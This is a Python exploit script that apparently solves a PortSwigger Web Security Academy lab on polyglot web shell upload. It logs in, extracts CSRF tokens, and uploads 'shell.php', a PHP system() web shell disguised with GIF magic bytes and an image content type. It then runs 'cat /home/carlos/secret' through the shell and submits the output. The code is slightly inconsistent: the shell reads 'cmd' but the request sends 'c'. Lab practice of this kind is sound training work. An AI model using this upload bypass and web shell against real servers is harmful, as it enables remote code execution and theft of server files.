# python file_upload_solution_6.py -t https://0ab800c10450d37280a6f85e002a00cf.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3
import sys

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class FileUploadExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def login(self):
        login_url = f"{self.url}/login"
        print(f"\n[*] Step 1: fetch url: {login_url} to get csrf token.")

        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        if not csrf_token:
            print("[-] ERROR: Cannot found CSRF Token in Login page.")
            return False

        print(f"[*] Login with username: {self.username} and password: {self.password}")
        data = {
            "username": self.username,
            "password": self.password,
            "csrf": csrf_token
        }

        res_post = self.session.post(login_url, data=data)
        if "Log out" in res_post.text or "My account" in res_post.text:
            print("[+] Login successfully!")
            return True

        print("[-] Login failed!")
        return False

    def upload_shell(self):
        print(f"\n[*] Step 2: Upload Web Shell")
        account_url = f"{self.url}/my-account?id={self.username}"

        res = self.session.get(account_url)
        csrf_token = self.extract_csrf_token(res.text)

        upload_avatar_url = f"{self.url}/my-account/avatar"
        upload_avatar_data = {
            "user": self.username,
            "csrf": csrf_token
        }

        # 1. Khai báo Magic Bytes của GIF
        magic_bytes = b"GIF89a"

        # 2. Khai báo PHP Shell (Nhớ thêm tiền tố b"" để biến nó thành kiểu Bytes)
        # Xuống dòng \n sau magic byte để code PHP không bị lỗi cú pháp
        php_shell = b"\n<?php system($_GET['cmd']); ?>"

        # 3. Nối Magic Bytes và Shell lại với nhau
        web_shell_content = magic_bytes + php_shell

        file_upload = {
            "avatar": ('shell.php', web_shell_content, "image/png")
        }

        res_upload = self.session.post(upload_avatar_url, data=upload_avatar_data, files=file_upload)
        if res_upload.status_code == 200 and "has been uploaded" in res_upload.text:
            print(f"[+] Upload Web Shell successfully!")
            return True
        return False

    def execute_command(self):
        print(f"\n[*] Step 3: Execute Command")
        raw_command = "cat /home/carlos/secret"
        url_encode_command = urllib.parse.quote(raw_command)
        
        shell_url = f"{self.url}/files/avatars/shell.php?c={url_encode_command}"
        res = self.session.get(shell_url)
        
        if res.status_code == 200:
            match = re.findall(r"(?<=\s).*", res.text)
            print(f"[+] Flag: {match[0]}")
            return match[0]
            
        print("[-] ERROR: Web Shell not found.")
        return None

    def submit_solution(self, flag):
        print(f"\n[*] Step 4: Submit Solution")
        submit_url = f"{self.url}/submitSolution"
        submit_data = {'answer': flag}
        
        res = self.session.post(submit_url, data=submit_data)
        if res.status_code == 200:
            print("[+] Solve Lab!")
        else:
            print("[-] Failed Submit Flag.")

def main():
    parser = argparse.ArgumentParser(description="Lab: Remote code execution via polyglot web shell upload")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--user", default="wiener", help="Username (default: wiener)")
    parser.add_argument("-p", "--password", default="peter", help="Password (default: peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = FileUploadExploit(args.target, args.user, args.password, args.proxy)

    if not exploit_bot.login():
        print("[-] Aborting: Login sequence failed.")
        sys.exit(1)

    if not exploit_bot.upload_shell():
        print("[-] Aborting: Failed to upload web shell payload.")
        sys.exit(1)

    flag = exploit_bot.execute_command()
    if not flag:
        print("[-] Aborting: Failed to execute command or retrieve the flag.")
        sys.exit(1)

    # 4. Final step
    exploit_bot.submit_solution(flag)

if __name__ == "__main__":
    main()
